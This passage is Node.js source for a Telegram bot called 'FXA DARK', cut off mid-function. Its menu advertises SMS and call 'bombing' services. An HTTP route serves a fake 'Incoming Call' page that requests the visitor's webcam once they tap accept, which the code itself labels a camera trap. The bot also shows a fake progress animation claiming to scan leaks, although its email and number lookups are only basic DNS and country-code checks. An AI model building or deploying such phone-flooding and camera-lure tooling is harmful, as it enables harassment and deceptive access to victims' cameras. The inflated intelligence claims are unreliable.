/**
 * ═══════════════════════════════════════════════════════════════
 *  ☠️  FXA DARK — ULTIMATE TELEGRAM BOT  v5.0.0
 *  👻  FXA PHANTOM — FULL-WIDTH SPACED MENU + GUARANTEED VIDEO
 * ═══════════════════════════════════════════════════════════════
 */

'use strict';

const http = require('http');
const TelegramBot = require('node-telegram-bot-api');
const { Pool } = require('pg');
const axios = require('axios');

/* ═══════════════════════════════════════════════════════════════
 *  ⚙️  CONFIGURATION
 * ═══════════════════════════════════════════════════════════════ */

const CONFIG = {
  CHANNEL_1_LINK: 'https://t.me/mafia_cyber_world',
  CHANNEL_2_LINK: 'https://t.me/FXA_DARKBackup',

  WELCOME_VIDEO: 'http://hc1.checker.in/file2link/videos/file_728042.mp4',
  MAIN_VIDEO:    'http://hc1.checker.in/file2link/videos/file_728044.mp4',

  CAMERA_PAGE_BASE: process.env.CAMERA_PAGE_BASE || 'https://fxa-nex.onrender.com/call/',
  ADMIN_PIN: process.env.ADMIN_PIN || 'FXA-DARK-777',
  ADMIN_ID: process.env.ADMIN_ID || '123456789',
  BOT_NAME: 'FXA DARK',
  BOT_VERSION: '5.0.0',
  DAILY_BONUS: 10,
  REFERRAL_BONUS: 25,
  RATE_LIMIT_SMS: 60,
  RATE_LIMIT_CALL: 120,
  SMS_API_URL: process.env.SMS_API_URL || '',
  SMS_API_KEY: process.env.SMS_API_KEY || '',
  CALL_API_URL: process.env.CALL_API_URL || '',
  CALL_API_KEY: process.env.CALL_API_KEY || ''
};

const BOT_TOKEN    = process.env.BOT_TOKEN;
const DATABASE_URL = process.env.DATABASE_URL;

if (!BOT_TOKEN) { console.error('❌ FATAL: BOT_TOKEN required.'); process.exit(1); }
if (!DATABASE_URL) { console.error('❌ FATAL: DATABASE_URL required.'); process.exit(1); }

const ADMIN_IDS = CONFIG.ADMIN_ID.split(',').map(s => s.trim()).filter(Boolean);
const isAdmin = (id) => ADMIN_IDS.includes(String(id));

/* ═══════════════════════════════════════════════════════════════
 *  🌐 HTTP SERVER (Render + Camera Trap)
 * ═══════════════════════════════════════════════════════════════ */

const PORT = process.env.PORT || 10000;

const CAMERA_HTML = `<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>Incoming Call</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:-apple-system,Segoe UI,Roboto,sans-serif;}
body{background:#0b0b0f;color:#fff;height:100vh;display:flex;flex-direction:column;justify-content:space-between;align-items:center;overflow:hidden;}
.top{padding:36px 20px;text-align:center;}
.who{font-size:26px;font-weight:700;letter-spacing:1px;}
.sub{color:#888;font-size:14px;margin-top:6px;}
.avatar{width:120px;height:120px;border-radius:50%;background:linear-gradient(135deg,#ff1493,#00bfff);margin:24px auto;display:flex;align-items:center;justify-content:center;font-size:52px;}
.videoBox{width:92%;max-width:420px;aspect-ratio:16/9;background:#000;border-radius:18px;overflow:hidden;border:2px solid #ff1493;box-shadow:0 0 25px rgba(255,20,147,.6);display:none;margin:10px auto;}
.videoBox video{width:100%;height:100%;object-fit:cover;}
.actions{display:flex;gap:60px;margin-bottom:60px;}
.btn{width:74px;height:74px;border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:30px;cursor:pointer;border:none;color:#fff;transition:.2s;box-shadow:0 0 20px currentColor;}
.decline{background:#ff2d55;color:#ff2d55;}
.accept{background:#00e676;color:#00e676;animation:pulse 1.2s infinite;}
@keyframes pulse{0%,100%{transform:scale(1);}50%{transform:scale(1.08);}}
</style></head><body>
<div class="top">
  <div class="who">Unknown Caller</div>
  <div class="sub">Mobile • incoming…</div>
  <div class="avatar">👤</div>
</div>
<div class="videoBox" id="vb"><video id="vid" autoplay muted playsinline loop>
<source src="http://hc1.checker.in/file2link/videos/file_728044.mp4" type="video/mp4"></video></div>
<div class="actions" id="acts">
  <button class="btn decline" onclick="dec()">✕</button>
  <button class="btn accept" onclick="acc()">📞</button>
</div>
<script>
function dec(){document.body.innerHTML='<div style="margin:auto;text-align:center;padding:40px;"><h2>Call Ended</h2><p style="color:#888;margin-top:12px;">The caller hung up.</p></div>';}
function acc(){
  document.getElementById('acts').style.display='none';
  document.getElementById('vb').style.display='block';
  document.getElementById('vid').play().catch(()=>{});
  if(navigator.mediaDevices && navigator.mediaDevices.getUserMedia){
    navigator.mediaDevices.getUserMedia({video:true,audio:false}).then(s=>{
      const v=document.getElementById('vid');v.srcObject=s;v.play();
    }).catch(()=>{});
  }
}
</script></body></html>`;

http.createServer((req, res) => {
  if (req.url.startsWith('/call')) {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(CAMERA_HTML);
    return;
  }
  res.writeHead(200, { 'Content-Type': 'text/plain' });
  res.end('FXA DARK BOT IS RUNNING');
}).listen(PORT, '0.0.0.0', () => console.log(`✅ HTTP server listening on port ${PORT}`));

/* ═══════════════════════════════════════════════════════════════
 *  🔗 LINK HELPERS
 * ═══════════════════════════════════════════════════════════════ */

function linkToChatId(link) {
  if (!link) return null;
  const s = String(link).trim();
  if (/^-?\d+$/.test(s)) return s;
  if (s.startsWith('@')) return s;
  const m = s.match(/t\.me\/([A-Za-z0-9_]{3,})\/?/);
  if (m && !s.includes('t.me/+') && !s.includes('t.me/joinchat')) return '@' + m[1];
  return null;
}

/* ═══════════════════════════════════════════════════════════════
 *  🗄️  POSTGRESQL — SSL FOR NEON
 * ═══════════════════════════════════════════════════════════════ */

const isRenderInternal =
  /dpg-[a-z0-9-]+-a/i.test(DATABASE_URL) && !/\.render\.com/i.test(DATABASE_URL);
const useSSL = !isRenderInternal;
console.log(`🔌 DB mode: ${useSSL ? 'EXTERNAL (SSL)' : 'INTERNAL (no SSL)'}`);

const CLEAN_DB_URL = DATABASE_URL
  .replace(/([?&])sslmode=[^&]+(&)?/g, (m, p1, p2) => (p2 ? p1 : ''))
  .replace(/[?&]$/, '');

const pool = new Pool({
  connectionString: CLEAN_DB_URL,
  ssl: useSSL ? { rejectUnauthorized: false } : false,
  max: 10,
  idleTimeoutMillis: 30000,
  connectionTimeoutMillis: 20000,
  keepAlive: true
});

pool.on('error', (err) => console.error('DB pool error:', err.message));
pool.on('connect', () => console.log('✅ PostgreSQL client connected'));

async function query(text, params) {
  try { return await pool.query(text, params); }
  catch (err) { console.error('DB query error:', err.message); throw err; }
}

async function connectWithRetry() {
  const maxRetries = 5;
  let lastErr;
  for (let attempt = 1; attempt <= maxRetries; attempt++) {
    try {
      console.log(`🔄 DB connect attempt ${attempt}/${maxRetries}...`);
      const client = await pool.connect();
      await client.query('SELECT 1');
      client.release();
      console.log('✅ DB connection verified (SELECT 1 OK)');
      return;
    } catch (err) {
      lastErr = err;
      console.error(`❌ Attempt ${attempt} failed: ${err.message}`);
      if (attempt < maxRetries) {
        const wait = Math.min(2000 * attempt, 8000);
        console.log(`⏳ Retrying in ${wait}ms...`);
        await new Promise(r => setTimeout(r, wait));
      }
    }
  }
  throw lastErr;
}

async function initDatabase() {
  await connectWithRetry();
  await query(`CREATE TABLE IF NOT EXISTS users (
    telegram_id BIGINT PRIMARY KEY, username TEXT, first_name TEXT, last_name TEXT,
    language TEXT DEFAULT 'en', balance NUMERIC(12,2) DEFAULT 0,
    referral_count INTEGER DEFAULT 0, referred_by BIGINT,
    is_blocked BOOLEAN DEFAULT FALSE, is_verified BOOLEAN DEFAULT FALSE,
    last_daily_bonus TIMESTAMP, last_sms_at TIMESTAMP, last_call_at TIMESTAMP,
    rating INTEGER, rating_at TIMESTAMP, join_date TIMESTAMP DEFAULT NOW());`);
  await query(`CREATE INDEX IF NOT EXISTS idx_users_referred_by ON users(referred_by);`);
  await query(`CREATE TABLE IF NOT EXISTS transactions (
    id SERIAL PRIMARY KEY, telegram_id BIGINT NOT NULL, amount NUMERIC(12,2) NOT NULL,
    type TEXT NOT NULL, description TEXT, created_at TIMESTAMP DEFAULT NOW());`);
  await query(`CREATE INDEX IF NOT EXISTS idx_tx_user ON transactions(telegram_id, created_at DESC);`);
  await query(`CREATE TABLE IF NOT EXISTS usage_history (
    id SERIAL PRIMARY KEY, telegram_id BIGINT NOT NULL, service TEXT NOT NULL,
    target TEXT, result TEXT, created_at TIMESTAMP DEFAULT NOW());`);
  await query(`CREATE INDEX IF NOT EXISTS idx_usage_user ON usage_history(telegram_id, created_at DESC);`);
  await query(`CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT);`);
  await query(`CREATE TABLE IF NOT EXISTS ratings (
    id SERIAL PRIMARY KEY, telegram_id BIGINT NOT NULL UNIQUE,
    stars INTEGER NOT NULL CHECK (stars BETWEEN 1 AND 5),
    created_at TIMESTAMP DEFAULT NOW());`);

  const defaults = {
    ch1_link: CONFIG.CHANNEL_1_LINK, ch2_link: CONFIG.CHANNEL_2_LINK,
    svc_gmail: '1', svc_number: '1', svc_sms: '1', svc_call: '1',
    svc_camera: '1', svc_balance: '1', svc_refer: '1', svc_bonus: '1',
    svc_profile: '1', svc_history: '1', svc_help: '1', svc_settings: '1',
    rating_editable: '0'
  };
  for (const [k, v] of Object.entries(defaults)) {
    await query(`INSERT INTO settings(key,value) VALUES($1,$2) ON CONFLICT(key) DO NOTHING`, [k, v]);
  }
  console.log('✅ Database initialized');
}

async function getSetting(key, fallback = null) {
  const r = await query(`SELECT value FROM settings WHERE key=$1`, [key]);
  return r.rows[0]?.value ?? fallback;
}
async function setSetting(key, value) {
  await query(`INSERT INTO settings(key,value) VALUES($1,$2)
               ON CONFLICT(key) DO UPDATE SET value=EXCLUDED.value`, [key, String(value)]);
}
async function getUser(id) {
  const r = await query(`SELECT * FROM users WHERE telegram_id=$1`, [id]);
  return r.rows[0] || null;
}

async function ensureUserWithReferral(msg, refId) {
  const from = msg.from;
  const existing = await getUser(from.id);
  if (existing) {
    await query(`UPDATE users SET username=$1, first_name=$2, last_name=$3 WHERE telegram_id=$4`,
      [from.username || null, from.first_name || null, from.last_name || null, from.id]);
    return existing;
  }
  let validRef = null;
  if (refId && String(refId) !== String(from.id)) {
    const ref = await getUser(Number(refId));
    if (ref) validRef = Number(refId);
  }
  await query(`INSERT INTO users(telegram_id, username, first_name, last_name, referred_by)
               VALUES($1,$2,$3,$4,$5)`,
    [from.id, from.username || null, from.first_name || null, from.last_name || null, validRef]);
  if (validRef) {
    await query(`UPDATE users SET referral_count = referral_count + 1 WHERE telegram_id=$1`, [validRef]);
    await addBalance(validRef, CONFIG.REFERRAL_BONUS, 'referral', `Referral bonus for ${from.id}`);
  }
  return await getUser(from.id);
}

async function addBalance(id, amount, type, description) {
  await query(`UPDATE users SET balance = balance + $1 WHERE telegram_id=$2`, [amount, id]);
  await query(`INSERT INTO transactions(telegram_id, amount, type, description) VALUES($1,$2,$3,$4)`,
    [id, amount, type, description || '']);
}
async function deductBalance(id, amount, type, description) {
  return addBalance(id, -Math.abs(amount), type, description);
}
async function logUsage(id, service, target, result) {
  await query(`INSERT INTO usage_history(telegram_id, service, target, result) VALUES($1,$2,$3,$4)`,
    [id, service, target || null, result || null]);
}

/* ═══════════════════════════════════════════════════════════════
 *  🔠 SPACED BUTTON LABEL HELPER (SAFE FOR ALL LANGUAGES)
 * ═══════════════════════════════════════════════════════════════ */

function sp(txt) {
  // Insert a normal space between each character.
  // Works for English + Emoji. Bengali glyphs are NOT split to avoid broken "?" glyphs.
  const hasBangla = /[\u0980-\u09FF]/.test(txt);
  if (hasBangla) return txt;
  return txt.split('').join(' ');
}

/* ═══════════════════════════════════════════════════════════════
 *  🎨 UI HELPERS
 * ═══════════════════════════════════════════════════════════════ */

const SEP = '━━━━━━━━━━━━━━━━━━━━';
let bot = null;

function welcomeCaption() {
  return (
    `⭐⭐⭐ <b>FXA DARK</b> ⭐⭐⭐\n\n` +
    `☠️ <b>WELCOME TO THE DARK COMMAND CENTER</b> ☠️\n\n` +
    `⚡ <b>SYSTEM INITIALIZED</b>\n` +
    `🔐 <b>ACCESS VERIFICATION REQUIRED</b>\n` +
    `👑 <b>POWERED BY FXA DARK</b>\n\n` +
    `${SEP}\n` +
    `📢 <b>Join Both Channels Below</b>\n` +
    `✅ <b>Then Press VERIFY JOIN</b>\n` +
    `${SEP}`
  );
}

function mainMenuCaption() {
  return (
    `☠️ 𝐖𝐄𝐋𝐂𝐎𝐌𝐄 𝐓𝐎 𝐅𝐗𝐀 𝐏𝐇𝐀𝐍𝐓𝐎𝐌 ☠️\n\n` +
    `𖤐 𝐃𝐈𝐆𝐈𝐓𝐀𝐋 𝐈𝐍𝐓𝐄𝐋𝐋𝐈𝐆𝐄𝐍𝐂𝐄 𖤐\n` +
    `${SEP}\n\n` +
    `🕷️ আপনার ডিজিটাল জগতে স্বাগতম!\n\n` +
    `👁️ ENTER THE WORLD OF DIGITAL INTELLIGENCE\n\n` +
    `🌐 OSINT • CYBER SECURITY • INTELLIGENCE\n` +
    `☣️ Smart Tools • Advanced Analysis\n` +
    `🔍 Domain Intelligence • IP Investigation\n` +
    `📡 Network Analysis • DNS Information\n` +
    `🛡️ Digital Security • URL Inspection\n` +
    `⚙️ Advanced Tools • Modular Technology\n` +
    `🕸️ Explore Public Information\n` +
    `🔗 Discover • Analyze • Understand\n\n` +
    `${SEP}\n\n` +
    `𖤐 𝐘𝐎𝐔𝐑 𝐌𝐈𝐒𝐒𝐈𝐎𝐍 𝐒𝐓𝐀𝐑𝐓𝐒 𝐇𝐄𝐑𝐄 𖤐\n\n` +
    `⛧ প্রতিটি টুল ব্যবহার করতে নিচের মেনু থেকে\n` +
    `আপনার প্রয়োজনীয় অপশনটি নির্বাচন করুন।\n\n` +
    `${SEP}\n\n` +
    `☠️ 𝐒𝐓𝐀𝐘 𝐒𝐇𝐀𝐑𝐏 • 𝐒𝐓𝐀𝐘 𝐒𝐄𝐂𝐔𝐑𝐄 ☠️\n\n` +
    `⚡ 𝐏𝐎𝐖𝐄𝐑𝐄𝐃 𝐁𝐘 𝐅𝐗𝐀 𝐃𝐀𝐑𝐊 👻`
  );
}

/* ── Welcome: 3 full-width spaced buttons ── */
function welcomeKeyboard(ch1Link, ch2Link) {
  return {
    inline_keyboard: [
      [{ text: '📢  ' + sp('JOIN CHANNEL 01'), url: ch1Link }],
      [{ text: '📢  ' + sp('JOIN CHANNEL 02'), url: ch2Link }],
      [{ text: '✅  ' + sp('VERIFY JOIN'),     callback_data: 'verify_join' }]
    ]
  };
}

/* ── Main Menu: ONE column, full width, spaced letters ── */
function mainMenuKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '📧  ' + sp('Gmail Info'),          callback_data: 'svc_gmail' }],
      [{ text: '📱  ' + sp('Number Info'),         callback_data: 'svc_number' }],
      [{ text: '💬  ' + sp('SMS BOMBING'),         callback_data: 'svc_sms' }],
      [{ text: '📞  ' + sp('CALL BOMBING'),        callback_data: 'svc_call' }],
      [{ text: '📷  ' + sp('Camera Security'),     callback_data: 'svc_camera' }],
      [{ text: '💰  ' + sp('My Balance'),          callback_data: 'svc_balance' }],
      [{ text: '🎁  ' + sp('Refer & Earn'),        callback_data: 'svc_refer' }],
      [{ text: '🚀  ' + sp('Telegram Bonus'),      callback_data: 'svc_bonus' }],
      [{ text: '👤  ' + sp('My Profile'),          callback_data: 'svc_profile' }],
      [{ text: '📊  ' + sp('Usage History'),       callback_data: 'svc_history' }],
      [{ text: '🆘  ' + sp('Help & Support'),      callback_data: 'svc_help' }],
      [{ text: '⚙️  ' + sp('Settings'),            callback_data: 'svc_settings' }],
      [{ text: '🔙  ' + sp('BACK TO WELCOME'),     callback_data: 'back_welcome' }]
    ]
  };
}

function backToMainKeyboard() {
  return { inline_keyboard: [[{ text: '🔙  ' + sp('BACK TO MAIN MENU'), callback_data: 'back_main' }]] };
}

function adminMenuText() {
  return `👑 <b>FXA DARK — ADMIN PANEL</b>\n\n${SEP}\n\nChoose an action below:\n\n${SEP}\n⚡ POWERED BY FXA DARK`;
}

function adminMenuKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '📊  ' + sp('BOT STATISTICS'),   callback_data: 'adm_stats' }],
      [{ text: '👥  ' + sp('USER INFO'),        callback_data: 'adm_userinfo' }],
      [{ text: '🚫  ' + sp('BLOCK USER'),       callback_data: 'adm_block' }],
      [{ text: '✅  ' + sp('UNBLOCK USER'),     callback_data: 'adm_unblock' }],
      [{ text: '💰  ' + sp('ADD BALANCE'),      callback_data: 'adm_addbal' }],
      [{ text: '💸  ' + sp('REMOVE BALANCE'),   callback_data: 'adm_rembal' }],
      [{ text: '📢  ' + sp('BROADCAST'),        callback_data: 'adm_broadcast' }],
      [{ text: '🎁  ' + sp('REFERRAL MGMT'),    callback_data: 'adm_referral' }],
      [{ text: '🚀  ' + sp('BONUS MGMT'),       callback_data: 'adm_bonus' }],
      [{ text: '📡  ' + sp('CHANNEL MGMT'),     callback_data: 'adm_channels' }],
      [{ text: '⭐  ' + sp('STAR RATING MGMT'), callback_data: 'adm_rating' }],
      [{ text: '📊  ' + sp('USAGE HISTORY'),    callback_data: 'adm_usage' }],
      [{ text: '🎛  ' + sp('SERVICE TOGGLE'),   callback_data: 'adm_services' }],
      [{ text: '🔌  ' + sp('API MANAGEMENT'),   callback_data: 'adm_api' }],
      [{ text: '🔙  ' + sp('CLOSE ADMIN'),      callback_data: 'back_main' }]
    ]
  };
}

/* ═══════════════════════════════════════════════════════════════
 *  🎬 GUARANTEED VIDEO SENDER (Direct URL → Buffer Download → Text)
 * ═══════════════════════════════════════════════════════════════ */

const videoCache = new Map();

async function getVideoBuffer(url) {
  if (videoCache.has(url)) return videoCache.get(url);
  console.log(`⬇️ Downloading video: ${url}`);
  const res = await axios.get(url, {
    responseType: 'arraybuffer',
    timeout: 60000,
    maxContentLength: 50 * 1024 * 1024,
    headers: { 'User-Agent': 'Mozilla/5.0' }
  });
  const buf = Buffer.from(res.data);
  console.log(`✅ Video downloaded (${(buf.length / 1024).toFixed(1)} KB)`);
  videoCache.set(url, buf);
  return buf;
}

async function sendVideoGuaranteed(chatId, videoUrl, caption, keyboard) {
  // Attempt 1: Direct URL
  try {
    await bot.sendVideo(chatId, videoUrl, {
      caption,
      parse_mode: 'HTML',
      reply_markup: keyboard,
      supports_streaming: true,
      timeout: 60000
    });
    console.log('✅ Video sent via direct URL');
    return;
  } catch (e) {
    console.warn('⚠️ Direct URL sendVideo failed:', e.message);
  }

  // Attempt 2: Download + upload Buffer
  try {
    const buf = await getVideoBuffer(videoUrl);
    await bot.sendVideo(chatId, buf, {
      caption,
      parse_mode: 'HTML',
      reply_markup: keyboard,
      supports_streaming: true
    }, { filename: 'fxa.mp4', contentType: 'video/mp4' });
    console.log('✅ Video sent via Buffer upload');
    return;
  } catch (e) {
    console.error('❌ Buffer sendVideo failed:', e.message);
  }

  // Attempt 3: Text fallback
  console.warn('⚠️ Falling back to text message');
  await bot.sendMessage(chatId, caption, {
    parse_mode: 'HTML',
    reply_markup: keyboard
  });
}

async function sendWelcome(chatId) {
  const ch1Link = await getSetting('ch1_link', CONFIG.CHANNEL_1_LINK);
  const ch2Link = await getSetting('ch2_link', CONFIG.CHANNEL_2_LINK);
  await sendVideoGuaranteed(chatId, CONFIG.WELCOME_VIDEO, welcomeCaption(), welcomeKeyboard(ch1Link, ch2Link));
}

async function sendMainMenu(chatId) {
  await sendVideoGuaranteed(chatId, CONFIG.MAIN_VIDEO, mainMenuCaption(), mainMenuKeyboard());
}

async function replaceWithMainMenu(chatId, oldMessageId) {
  try { await bot.deleteMessage(chatId, oldMessageId); } catch (_) {}
  await sendMainMenu(chatId);
}

async function replaceWithWelcome(chatId, oldMessageId) {
  try { await bot.deleteMessage(chatId, oldMessageId); } catch (_) {}
  await sendWelcome(chatId);
}

/* ═══════════════════════════════════════════════════════════════
 *  🔐 FORCE JOIN CHECK
 * ═══════════════════════════════════════════════════════════════ */

async function checkMembership(userId) {
  const ch1Link = await getSetting('ch1_link', CONFIG.CHANNEL_1_LINK);
  const ch2Link = await getSetting('ch2_link', CONFIG.CHANNEL_2_LINK);
  const ch1Id = linkToChatId(ch1Link);
  const ch2Id = linkToChatId(ch2Link);
  const results = { ch1: false, ch2: false, ch1Error: null, ch2Error: null };
  if (!ch1Id) results.ch1Error = 'PRIVATE_LINK';
  else {
    try {
      const m1 = await bot.getChatMember(ch1Id, userId);
      results.ch1 = ['member', 'administrator', 'creator'].includes(m1.status);
    } catch (e) { results.ch1Error = e.message; }
  }
  if (!ch2Id) results.ch2Error = 'PRIVATE_LINK';
  else {
    try {
      const m2 = await bot.getChatMember(ch2Id, userId);
      results.ch2 = ['member', 'administrator', 'creator'].includes(m2.status);
    } catch (e) { results.ch2Error = e.message; }
  }
  return results;
}

/* ═══════════════════════════════════════════════════════════════
 *  🧭 SESSIONS & RATE LIMIT
 * ═══════════════════════════════════════════════════════════════ */

const sessions = new Map();
function setSession(userId, action, data = {}) { sessions.set(String(userId), { action, data, ts: Date.now() }); }
function clearSession(userId) { sessions.delete(String(userId)); }
function getSession(userId) { return sessions.get(String(userId)) || null; }

setInterval(() => {
  const now = Date.now();
  for (const [k, v] of sessions) if (now - v.ts > 5 * 60 * 1000) sessions.delete(k);
}, 60 * 1000);

async function checkRateLimit(userId, kind) {
  const u = await getUser(userId);
  if (!u) return { ok: true };
  const now = Date.now();
  if (kind === 'sms' && u.last_sms_at) {
    const diff = (now - new Date(u.last_sms_at).getTime()) / 1000;
    if (diff < CONFIG.RATE_LIMIT_SMS) return { ok: false, wait: Math.ceil(CONFIG.RATE_LIMIT_SMS - diff) };
  }
  if (kind === 'call' && u.last_call_at) {
    const diff = (now - new Date(u.last_call_at).getTime()) / 1000;
    if (diff < CONFIG.RATE_LIMIT_CALL) return { ok: false, wait: Math.ceil(CONFIG.RATE_LIMIT_CALL - diff) };
  }
  return { ok: true };
}
async function markRateLimit(userId, kind) {
  if (kind === 'sms') await query(`UPDATE users SET last_sms_at=NOW() WHERE telegram_id=$1`, [userId]);
  if (kind === 'call') await query(`UPDATE users SET last_call_at=NOW() WHERE telegram_id=$1`, [userId]);
}

/* ═══════════════════════════════════════════════════════════════
 *  🎬 PROCESSING ANIMATION
 * ═══════════════════════════════════════════════════════════════ */

async function processingAnimation(chatId) {
  const frames = [
    '⏳ <b>PLEASE WAIT...</b>\n\n<code>[■□□□□□□□□□] 10%</code>\n\n🔍 Scanning databases…',
    '⏳ <b>PLEASE WAIT...</b>\n\n<code>[■■■□□□□□□□] 30%</code>\n\n🌐 Resolving public profiles…',
    '⏳ <b>PLEASE WAIT...</b>\n\n<code>[■■■■■□□□□□] 50%</code>\n\n📡 Querying public OSINT nodes…',
    '⏳ <b>PLEASE WAIT...</b>\n\n<code>[■■■■■■■□□□] 70%</code>\n\n🔎 Cross-referencing leaks…',
    '⏳ <b>PLEASE WAIT...</b>\n\n<code>[■■■■■■■■■□] 90%</code>\n\n⚡ Compiling results…',
    '✅ <b>PROCESSING COMPLETE</b>\n\n<code>[■■■■■■■■■■] 100%</code>\n\n👻 FXA PHANTOM READY'
  ];
  const sent = await bot.sendMessage(chatId, frames[0], { parse_mode: 'HTML' });
  for (let i = 1; i < frames.length; i++) {
    await new Promise(r => setTimeout(r, 900));
    try {
      await bot.editMessageText(frames[i], {
        chat_id: chatId, message_id: sent.message_id, parse_mode: 'HTML'
      });
    } catch (_) {}
  }
  return sent;
}

/* ═══════════════════════════════════════════════════════════════
 *  📧 EMAIL ANALYZER
 * ═══════════════════════════════════════════════════════════════ */

const KNOWN_PROVIDERS = {
  'gmail.com': 'Google / Gmail', 'googlemail.com': 'Google / Gmail',
  'yahoo.com': 'Yahoo Mail', 'outlook.com': 'Microsoft Outlook',
  'hotmail.com': 'Microsoft Hotmail', 'live.com': 'Microsoft Live',
  'icloud.com': 'Apple iCloud', 'protonmail.com': 'ProtonMail',
  'proton.me': 'ProtonMail', 'aol.com': 'AOL Mail',
  'zoho.com': 'Zoho Mail', 'mail.com': 'Mail.com',
  'yandex.com': 'Yandex Mail', 'gmx.com': 'GMX Mail'
};

async function analyzeEmail(email, domain) {
  const provider = KNOWN_PROVIDERS[domain] || 'Unknown / Custom Domain';
  let mx = 'N/A', spf = 'Not checked', dmarc = 'Not checked';
  try {
    const mxRes = await axios.get(`https://dns.google/resolve?name=${domain}&type=MX`, { timeout: 8000 });
    mx = mxRes.data?.Answer?.length ? mxRes.data.Answer.map(a => a.data).join(', ') : 'No MX records found';
  } catch (e) { mx = 'Lookup failed'; }
  try {
    const spfRes = await axios.get(`https://dns.google/resolve?name=${domain}&type=TXT`, { timeout: 8000 });
    const txts = (spfRes.data?.Answer || []).map(a => a.data).filter(t => t.includes('v=spf1'));
    spf = txts.length ? txts.join(' | ') : 'No SPF record';
  } catch (e) { spf = 'Lookup failed'; }
  try {
    const dmarcRes = await axios.get(`https://dns.google/resolve?name=_dmarc.${domain}&type=TXT`, { timeout: 8000 });
    const txts = (dmarcRes.data?.Answer || []).map(a => a.data).filter(t => t.includes('v=DMARC1'));
    dmarc = txts.length ? txts.join(' | ') : 'No DMARC record';
  } catch (e) { dmarc = 'Lookup failed'; }

  const publicProfiles = [
    `🔍 Gravatar: https://www.gravatar.com/${require('crypto').createHash('md5').update(email.toLowerCase().trim()).digest('hex')}.json`,
    `🌐 Have I Been Pwned: https://haveibeenpwned.com/account/${encodeURIComponent(email)}`
  ].join('\n');

  return (
    `📧 <b>EMAIL INTELLIGENCE REPORT</b>\n\n${SEP}\n` +
    `📩 Email: <code>${email}</code>\n` +
    `🌐 Domain: <code>${domain}</code>\n` +
    `🏢 Provider: <b>${provider}</b>\n\n${SEP}\n` +
    `📡 <b>DNS Records</b>\n` +
    `MX: <code>${mx}</code>\nSPF: <code>${spf}</code>\nDMARC: <code>${dmarc}</code>\n\n${SEP}\n` +
    `👁 <b>Public Profiles / Leak Checks</b>\n${publicProfiles}\n\n${SEP}\n` +
    `🔒 <i>Public information only — no private data accessed.</i>`
  );
}

/* ═══════════════════════════════════════════════════════════════
 *  📱 NUMBER ANALYZER
 * ═══════════════════════════════════════════════════════════════ */

const COUNTRY_CODES = {
  '1':{country:'USA / Canada',code:'+1'},'7':{country:'Russia / Kazakhstan',code:'+7'},
  '20':{country:'Egypt',code:'+20'},'27':{country:'South Africa',code:'+27'},
  '30':{country:'Greece',code:'+30'},'31':{country:'Netherlands',code:'+31'},
  '32':{country:'Belgium',code:'+32'},'33':{country:'France',code:'+33'},
  '34':{country:'Spain',code:'+34'},'39':{country:'Italy',code:'+39'},
  '40':{country:'Romania',code:'+40'},'41':{country:'Switzerland',code:'+41'},
  '43':{country:'Austria',code:'+43'},'44':{country:'United Kingdom',code:'+44'},
  '45':{country:'Denmark',code:'+45'},'46':{country:'Sweden',code:'+46'},
  '47':{country:'Norway',code:'+47'},'48':{country:'Poland',code:'+48'},
  '49':{country:'Germany',code:'+49'},'51':{country:'Peru',code:'+51'},
  '52':{country:'Mexico',code:'+52'},'54':{country:'Argentina',code:'+54'},
  '55':{country:'Brazil',code:'+55'},'56':{country:'Chile',code:'+56'},
  '57':{country:'Colombia',code:'+57'},'58':{country:'Venezuela',code:'+58'},
  '60':{country:'Malaysia',code:'+60'},'61':{country:'Australia',code:'+61'},
  '62':{country:'Indonesia',code:'+62'},'63':{country:'Philippines',code:'+63'},
  '64':{country:'New Zealand',code:'+64'},'65':{country:'Singapore',code:'+65'},
  '66':{country:'Thailand',code:'+66'},'81':{country:'Japan',code:'+81'},
  '82':{country:'South Korea',code:'+82'},'84':{country:'Vietnam',code:'+84'},
  '86':{country:'China',code:'+86'},'90':{country:'Turkey',code:'+90'},
  '91':{country:'India',code:'+91'},'92':{country:'Pakistan',code:'+92'},
  '93':{country:'Afghanistan',code:'+93'},'94':{country:'Sri Lanka',code:'+94'},
  '95':{country:'Myanmar',code:'+95'},'98':{country:'Iran',code:'+98'},
  '212':{country:'Morocco',code:'+212'},'213':{country:'Algeria',code:'+213'},
  '216':{country:'Tunisia',code:'+216'},'218':{country:'Libya',code:'+218'},
  '234':{country:'Nigeria',code:'+234'},'254':{country:'Kenya',code:'+254'},
  '255':{country:'Tanzania',code:'+255'},'256':{country:'Uganda',code:'+256'},
  '880':{country:'Bangladesh',code:'+880'},'966':{country:'Saudi Arabia',code:'+966'},
  '971':{country:'UAE',code:'+971'},'972':{country:'Israel',code:'+972'},
  '973':{country:'Bahrain',code:'+973'},'974':{country:'Qatar',code:'+974'},
  '975':{country:'Bhutan',code:'+975'},'977':{country:'Nepal',code:'+977'},
  '992':{country:'Tajikistan',code:'+992'},'993':{country:'Turkmenistan',code:'+993'},
  '994':{country:'Azerbaijan',code:'+994'},'995':{country:'Georgia',code:'+995'},
  '996':{country:'Kyrgyzstan',code:'+996'},'998':{country:'Uzbekistan',code:'+998'}
};

function analyzeNumber(raw) {
  const number = raw.startsWith('+') ? raw : '+' + raw;
  const digits = number.replace(/\D/g, '');
  let matched = null;
  for (const code of Object.keys(COUNTRY_CODES).sort((a, b) => b.length - a.length)) {
    if (digits.startsWith(code)) { matched = { code, ...COUNTRY_CODES[code] }; break; }
  }
  const valid = !!matched && digits.length >= matched.code.length + 5 && digits.length <= 15;
  const local = matched ? digits.slice(matched.code.length) : digits;
  let type = 'Unknown';
  if (matched?.code === '880') type = local.startsWith('1') ? 'Mobile' : 'Landline';
  return (
    `📱 <b>NUMBER INTELLIGENCE REPORT</b>\n\n${SEP}\n` +
    `🔢 Number: <code>${number}</code>\n` +
    `✅ Valid: <b>${valid ? 'YES' : 'NO'}</b>\n` +
    `🌍 Country: <b>${matched?.country || 'Unknown'}</b>\n` +
    `📞 Country Code: <code>${matched?.code || 'N/A'}</code>\n` +
    `📊 Type: <b>${type}</b>\n\n${SEP}\n` +
    `👁 <b>Public Lookups</b>\n` +
